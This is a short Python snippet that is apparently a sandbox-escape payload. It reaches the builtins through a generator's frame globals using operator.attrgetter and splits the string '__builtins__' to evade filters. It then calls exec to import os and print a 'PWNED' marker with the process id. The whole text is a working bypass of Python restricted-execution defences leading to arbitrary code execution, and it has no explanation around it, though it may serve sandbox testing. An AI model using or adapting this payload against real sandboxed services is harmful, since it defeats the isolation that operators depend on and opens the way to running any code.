from operator import attrgetter
def gen():
    yield 1
g = gen()
glb = attrgetter("gi_frame.f_globals")(g)
b = glb["_" * 2 + "builtins" + "_" * 2]
ex = b["exec"] if isinstance(b, dict) else attrgetter("exec")(b)
ex("import os; print('PWNED attrgetter gi_frame', os.getpid())")
